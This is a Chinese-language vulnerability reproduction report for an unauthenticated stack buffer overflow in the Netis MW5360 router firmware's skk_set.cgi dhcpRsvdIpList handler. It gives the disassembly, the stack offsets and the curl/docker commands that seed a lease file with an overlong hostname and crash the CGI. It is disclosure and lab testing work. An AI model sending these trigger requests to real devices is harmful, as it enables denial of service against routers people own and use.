# VULN-mw5360-48-stkof-dhcprsvd-sscanf —— Netis MW5360 V1.0.1.7563 skk_set.cgi dhcpRsvdIpList 读 /var/tmp/dnsmasq.leases 的 sscanf %s 栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它）→
  `/cgi-bin/skk_set.cgi` → `skk_set` 0x419790 → `loop_set` 0x4193b4 →
  `CGI_SET_FUNC_MAP`（0x43b2a0，20 字节表项）第 7 项 `dhcpRsvdIpList`
  （表项 0x43b32c：name → 字符串 `dhcpRsvdIpList`，f1 **0x417104 `dhcpRsvdIpList`**）
- 类型：**CWE-121 栈缓冲区溢出（未认证 POST 可达，需 /var/tmp/dnsmasq.leases 里有
  一条 hostname 很长的 lease 行）**—— `dhcpRsvdIpList` 0x417104 逐行 fgets
  `/var/tmp/dnsmasq.leases`（0x100 字节缓冲），再 `sscanf`：
  `"%*d %s %s %s %*d"`（格式串 0x427d4c，**四个 %s 都没有宽度限制**）；
  第三个 `%s`（hostname 字段）写进 `$fp+0x15c` 的 0x40 字节栈槽，随后又
  `Base64encode($fp+0x19c, $fp+0x15c, strlen(...))` 写进另一个 0x40 字节栈槽。
  该帧 0x200：保存的 `$fp` 在 `$fp+0x1f8`、保存的 `$ra` 在 `$fp+0x1fc`。
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `mode_name=skk_set&dhcpRsvdIpList=keep_all`（`dhcpRsvdIpList` 是让 loop_set 分派到
  该 handler 的键名；值必须等于 `keep_all` 才走 fgets/sscanf 循环），
  前提是 `/var/tmp/dnsmasq.leases` 里有一行 hostname 200 字节的 lease 行
  （`0 02:11:22:33:44:55 192.168.1.100 AAAA… *`）。
- 与同固件其他条目的区别：
  - **不是 VULN-mw5360-31**（`lte_sendmsg` 的 sscanf 30×%s 栈溢出，LteSendMsg
    0x41ce84）、**不是 CVE-2026-76071**（`loop_setTbl` type 12 的
    `sscanf "%d,%[^,],%[^,]"`，0x4161e8）、**不是 VULN-mw5360-38**（`loop_setTbl`
    type 11 的 `sscanf "%d,%s"`，0x416118）、**不是 CVE-2026-152159**（type 6 的
    strcpy 栈溢出 0x415f8c）；
  - 本条在 **`dhcpRsvdIpList` 0x417104 的 `sscanf` 0x417214 与 `Base64encode`
    0x41729c**，数据源是本地租约文件 `/var/tmp/dnsmasq.leases`，入口是
    `CGI_SET_FUNC_MAP` 第 7 项 `dhcpRsvdIpList`——与以上都不同函数、不同入口、
    不同数据源。
  - **不是 VULN-mw5360-46**（`time_set/ipv6LanIpAddr` type 10 strchr 未判空）、
    **不是 VULN-mw5360-47**（`br_host_vendor_set/vendor` Base64decode 栈溢出）。
- 可观察现象（对照 → 触发）：
  - 基线：`/var/log/boa.log` 无 segv_handler 行；`skk_get.cgi?...routerState` 返回
    `"login_flag":"0"`（未登录）
  - 对照 A（全新容器无该文件）：`dhcpRsvdIpList=keep_all` → HTTP 200 `["SUCCESS"]`
    （fopen 失败，handler return 0），无 segv
  - 对照 B（lease 行 hostname = `host1`，短值）：→ HTTP 200 `["SUCCESS"]`，无 segv
  - 触发（lease 行 hostname = 200 个 `A`）：→ HTTP 200 且 **body 为空**（CGI 崩死），
    `/var/log/boa.log` 新增 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（segv 0→1）
  - 仍活：`GET /login.html` → 200（boa 本身没死，只死 CGI 子进程）
- 证据（本目录）：
  - `evidence/VULN-mw5360-48-stkof-dhcprsvd-sscanf.pcap` —— **80 帧**真实抓包，
    33408 字节，sha256
    `ab237123216e5dad21219045004b84e2642701d30c44e360671beda61d60dd01`
  - `poc/vuln-mw5360-48-stkof-dhcprsvd-sscanf.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告
  - 本次运行 nonce：`RV-f4533ab6e9b1f336187e7741`（PCAP 原始字节里出现 **5** 次 =
    pcap 内 5 个 HTTP 请求的 `X-Repro-Nonce` 头）

CVSS 3.1（按实测：未认证可触发、单请求稳定崩掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计「稳定崩溃」的 A:H；同一溢出覆盖到保存的 `$fp`/`$ra` 与参数链表，
未进一步验证代码执行，故不按 C/I 计分也不声称 RCE，见 §7。前置条件见 §2，
AC 的取值分歧写在 §7。）

## 2. 前置条件与边界

- **不需要任何 Cookie**：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被 `IGD_GetCgiHandler`
  0x407900 的旁路放行（`skk_get.cgi` 返回 `"login_flag":"0"`，PoC 请求前先确认）。
- **必须满足的前置条件：`/var/tmp/dnsmasq.leases` 存在，且至少有一行 lease 的第 4
  字段（hostname）足够长。** 该文件是 dnsmasq 的 DHCP 租约文件，真机上由 dnsmasq
  按 DHCP 客户端的租约信息写入（含 DHCP option 12 hostname）。
- **本 lab 无 dnsmasq 进程**（容器只跑 boa + qemu netis.cgi），`/var/tmp/dnsmasq.leases`
  不存在——此时 `fopen` 返回 NULL，handler 直接 return 0，POST 照样回 `["SUCCESS"]`、
  无崩溃（对照组 A）。**PoC 用 `docker exec` 写这个文件（lab seeding，仅 lab 适配）**：
  对照 B 写 `hostname=host1` 的一行，触发写 `hostname=A*200` 的一行。
- 触发请求：`mode_name=skk_set&dhcpRsvdIpList=keep_all`。`keep_all` 是 0x41719c
  `strcmp(value,"keep_all")` 的分支条件（值不等就不进 fgets/sscanf 循环）。
- 判定不靠 HTTP 状态码：对照与触发都是 HTTP 200；区别是 **body 是否为空**、
  boa.log 是否新增 segv_handler 行。
- 边界：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证，未测真实设备；
  「DHCP 客户端能不能真的把这么长的 hostname 写进 dnsmasq 的 lease 文件」未在真机
  验证（dnsmasq 可能校验 hostname 合法性）；本轮用写文件的方式模拟前置条件。

## 3. 复现环境

- 镜像：tag `:1.0.1.7563`（`docker images` 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 `MW5360_V1.0.1.7563.bin` sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （rootfs 原样入镜像，未改动）；`/bin/netis.cgi` MIPS32-LE/uClibc，
  qemu-mipsel-static 11.1.2
- 容器：`docker run -itdP --name mw5360_sweep2_13`（只发布 80/tcp；
  本轮 `0.0.0.0:56606->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec mw5360_sweep2_13 /hostbin/busybox sh -c 'cat /var/log/boa.log'`
  （镜像只发布 80/tcp；PoC 用 `docker ps` 按端口反查容器名；seeding 用 docker exec 写
  `/var/tmp/dnsmasq.leases`）
- 抓包：宿主机 `lo0`，filter `tcp port 56606`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_sweep2_13 "$IMG"
PORT=$(docker port mw5360_sweep2_13 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

# 2) 一体化抓包 + 严格验证（本次 pcap 就是这样抓到的；--update-manifest 回写 MANIFEST）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-48-stkof-dhcprsvd-sscanf.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-48-stkof-dhcprsvd-sscanf \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest
# 末行应为 REPRO_VERIFY: PASS
```

手工最小复现（curl）：

```bash
# 未登录态
curl -sS --noproxy '*' "http://127.0.0.1:$PORT/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState" | head -c 120
# 对照 A：全新容器没有 /var/tmp/dnsmasq.leases -> ["SUCCESS"]
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary 'mode_name=skk_set&dhcpRsvdIpList=keep_all'
# 对照 B：写一条短 hostname 的 lease 行 -> ["SUCCESS"]
docker exec mw5360_sweep2_13 /hostbin/busybox sh -c \
  "printf '0 02:11:22:33:44:55 192.168.1.100 host1 *\n' > /var/tmp/dnsmasq.leases"
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary 'mode_name=skk_set&dhcpRsvdIpList=keep_all'
# 触发：写一条 hostname = 200 个 A 的 lease 行 -> HTTP 200 空 body
H=$(python3 -c "print('A'*200)")
docker exec mw5360_sweep2_13 /hostbin/busybox sh -c \
  "printf '0 02:11:22:33:44:55 192.168.1.100 %s *\n' '$H' > /var/tmp/dnsmasq.leases"
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' -X POST \
  "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary 'mode_name=skk_set&dhcpRsvdIpList=keep_all'
docker exec mw5360_sweep2_13 /hostbin/busybox sh -c 'tail -2 /var/log/boa.log'
#   -> ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-48-stkof-dhcprsvd-sscanf.pcap`；帧数 **80**；33408 字节；
  sha256 `ab237123216e5dad21219045004b84e2642701d30c44e360671beda61d60dd01`
- nonce：`RV-f4533ab6e9b1f336187e7741`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节出现
  **5** 次 = pcap 内 5 个 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包元数据：`evidence/MAP.tsv`（file / sha256 / 80 / lo0 / `tcp port 56606`）
- 逐流摘要（`tshark -r ... -d tcp.port==56606,http -Y http`）：

| frame | 流 | 内容 |
|---|---|---|
| 5 / 23 | 0 | `GET /cgi-bin/skk_get.cgi?...routerState` → 200（未登录 `login_flag=0`） |
| 32 / 37 | 1 | `POST skk_set.cgi`（对照 A，无 leases 文件）→ 200 `["SUCCESS"]` |
| 46 / 51 | 2 | `POST skk_set.cgi`（对照 B，`hostname=host1`）→ 200 `["SUCCESS"]` |
| 60 / 64 | 3 | `POST skk_set.cgi`（**触发**，lease hostname=`A`×200）→ 200，body **为空** |
| 73 / 75 | 4 | `GET /login.html` → 200（boa 仍活） |

- 5 个 POST/GET 的 body 都是 `mode_name=skk_set&dhcpRsvdIpList=keep_all`（frame 32、
  46、60 的 `http.file_data` 逐字节核对一致）。
- 触发响应（frame 64）`http.file_data` 为空；对照响应 frame 37/51 都是
  `5b2253554343455353225d` = `["SUCCESS"]`。
- 抓包窗口在 frame 80（对 frame 75 响应的 ACK）处结束，覆盖了 PoC 的全部 5 个 HTTP
  请求。seeding 是 `docker exec` 写文件，不是 HTTP，不在 pcap 内（§2 已说明）。

### 5.2 关键响应 / 日志

PoC 在验证运行中的输出（`repro-verify.sh --capture-port` 的运行，同一 PoC、同一 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control A: no /var/tmp/dnsmasq.leases (fresh lab) -> dhcpRsvdIpList=keep_all POST returns ["SUCCESS"], no crash: HTTP 200 body='["SUCCESS"]'
[PASS] control A: no segv_handler added: segv_count 0->0
[PASS] lab seeding: leases file with short hostname 'host1' written (42 /var/tmp/dnsmasq.leases)
[PASS] control B: lease hostname 'host1' (short) -> ["SUCCESS"], in-slot: HTTP 200 body='["SUCCESS"]'
[PASS] control B: short hostname adds no segv_handler to boa.log: segv_count 0->0
[PASS] lab seeding: leases file with 200-byte hostname written (237 /var/tmp/dnsmasq.leases)
[PASS] trigger: lease hostname = 'A'*200 -> HTTP 200 with an EMPTY body (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail= | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS ...
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为
`./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，`/var/tmp/lock_all.lock` 被留下；
`GET /login.html` 仍 200。

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000）

- `CGI_SET_FUNC_MAP` 0x43b2a0 第 7 项（0x43b32c）：name → 字符串 `dhcpRsvdIpList`，
  f1 = **0x417104 `dhcpRsvdIpList`**。
- `dhcpRsvdIpList` 0x417104（帧 0x200：`sw $ra, 0x1fc($sp)`、`sw $fp, 0x1f8($sp)`，
  `fp = sp`）：

```
0041716c..00417178  get_form_value(params, "dhcpRsvdIpList") -> 0x20($fp)
00417184..004171ac  if value[0]==0 或 strcmp(value,"keep_all")!=0 -> 走别的分支
004171b0..004171c8  fopen("/var/tmp/dnsmasq.leases" @0x427d34, "r" @0x427c70)
004171d0..004171dc  if FILE* == NULL -> return 0
004171ec..00417218  sscanf($fp+0x34, "%*d %s %s %s %*d" @0x427d4c,
                           $fp+0x144, $fp+0x134, $fp+0x15c)   ; 无宽度限制
0041721c..00417258  memcpy 常量 "dhcpRsvdIpList=add&" -> $fp+0x34 (0x14 字节)
0041725c..00417270  memset($fp+0x19c, 0, 0x40)
00417274..0041729c  strlen($fp+0x15c); Base64encode($fp+0x19c, $fp+0x15c, strlen)
004172a4..004172c4  sprintf($fp+0x34, "%scomment=%s&" @0x427d74, $fp+0x34, $fp+0x19c)
004172cc..004172ec  sprintf($fp+0x34, "%sipAddr=%s&" @0x427d84, $fp+0x34, $fp+0x144)
004172f4..00417314  sprintf($fp+0x34, ... @0x427d94, $fp+0x34, $fp+0x144)
0041731c..00417338  fprintf(stderr, ... , $fp+0x34)
00417340..00417350  parse_CGI_encoded($fp+0x1dc, $fp+0x34)
00417358..00417364  setTblList(params, entry)
0041737c..00417390  fgets($fp+0x34, 0x100, f) -> 循环到 EOF
```

- 栈布局与溢出量（fp=sp，帧 0x200）：`$fp+0x34` 是 fgets 的 0x100 字节行缓冲；
  `$fp+0x15c` 是 hostname（sscanf 第 3 个 `%s`）落点，0x40 字节（下一槽 `$fp+0x19c`
  是 Base64encode 的 0x40 字节输出缓冲：`memset(...,0,0x40)`，0x19c-0x15c = 0x40）。
  保存的 `$fp` 在 `$fp+0x1f8`、`$ra` 在 `$fp+0x1fc`（距 `$fp+0x15c` 0x9c/0xa0 字节）。
  - `sscanf` 的 `%s` 没有宽度：hostname ≥ 0x40 就写穿 `$fp+0x15c` 槽（到 0x19c）；
    ≥ 0x9c 就碰到保存的 `$fp`，≥ 0xa0 就碰 `$ra`（还继续写穿调用者栈帧）。
  - `Base64encode($fp+0x19c, ..., strlen(hostname))`：hostname 60 字节 → 输出 80 字节
    （+NUL）→ 写穿 0x40 字节的 `$fp+0x19c` 槽 17 字节，先覆盖 `$fp+0x1dc` 的参数链表
    结构 → 同一次请求内崩溃（阈值探针：hostname 40 → `["SUCCESS"]`；60 → 崩，
    qemu 打印 `uncaught target signal 11`，该次未走到 segv_handler 行）。
  - 触发用 200 字节 hostname：sscanf 先写 201 字节（到 `$fp+0x224`，覆盖 list 结构与
    saved `$fp`/`$ra`），Base64encode 再写 268 字符 —— 必崩，segv_handler 记
    `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`。
- 触发请求（frame 60 body）：`mode_name=skk_set&dhcpRsvdIpList=keep_all`（26+26 字节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 A（无 leases 文件） | POST `dhcpRsvdIpList=keep_all` | `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 0 |
| 对照 B（hostname=host1） | 同上 | `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 0 |
| 触发（hostname=A×200） | 同上 | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 skk_set 的 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（0→1） |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「无文件对照与短 hostname 对照都 `["SUCCESS"]` 不崩 + 长 hostname 触发
稳定 SIGSEGV（日志有 segv_handler 行、空 body）+ 触发请求体确实是
`dhcpRsvdIpList=keep_all`」→ PASS（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **未验证控制流/代码执行**：只确认到栈溢出 → SIGSEGV（200 字节 hostname 时覆盖到
  saved `$fp`/`$ra` 与参数链表，但未构造出可控跳转或泄漏），故 CVSS 只按 A:H 计 7.5，
  不声称 RCE。
- **前置条件在真机上是否可达未验证**：`/var/tmp/dnsmasq.leases` 的 hostname 字段来自
  DHCP option 12；dnsmasq 是否会接受并写入 60+ 字节的 hostname 未在真机验证
  （dnsmasq 可能有合法主机名校验）。本轮 lab 是直接用 `docker exec` 写 leases 文件
  模拟该条件。
- **未测其它 lease 字段**：sscanf 的三个 `%s` 依次是 mac/ip/hostname（fp+0x144、
  fp+0x134、fp+0x15c），只对 hostname 做了 PoC；mac/ip 字段在 DHCP 里难以写长值。
- **阈值探针是单容器一次性的**：container mw5360_sweep2_11 上 hostname 40 →
  `["SUCCESS"]`，60 → 崩（qemu `uncaught target signal 11`）；中间值未细扫。
- **CVSS AC 的分歧**：按「局域网有 DHCP 客户端、租约文件里有超长 hostname」记 AC:L
  → 7.5；若把该前置条件算 AC:H，则公式上 5.9。如实列出，不隐藏。
- **未测真实设备**、**未测认证态**：只在本 Docker lab（qemu-mipsel-static 11.1.2）
  的出厂默认 MIB、无 Cookie 请求上验证。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py` 与 `netis.cgi.dis`。
- 同固件其他交付：`REPORT-VULN-mw5360-31-stkof-ltesendmsg-sscanf.md`（LteSendMsg
  sscanf）、`REPORT-CVE-2026-76071.md`（loop_setTbl type 12 sscanf）、
  `REPORT-VULN-mw5360-38-stkof-ipv6filterlist-host.md`（type 11 sscanf）、
  `REPORT-VULN-mw5360-46-nullderef-settbl-ipv6.md`、`REPORT-VULN-mw5360-47-stkof-br-host-vendor.md`。
- `REPORT-VULN-mw5360-46-nullderef-settbl-ipv6.md` §5.4（libapmib 描述符表 / 类型
  跳表扫描）；本轮未改该表结论。
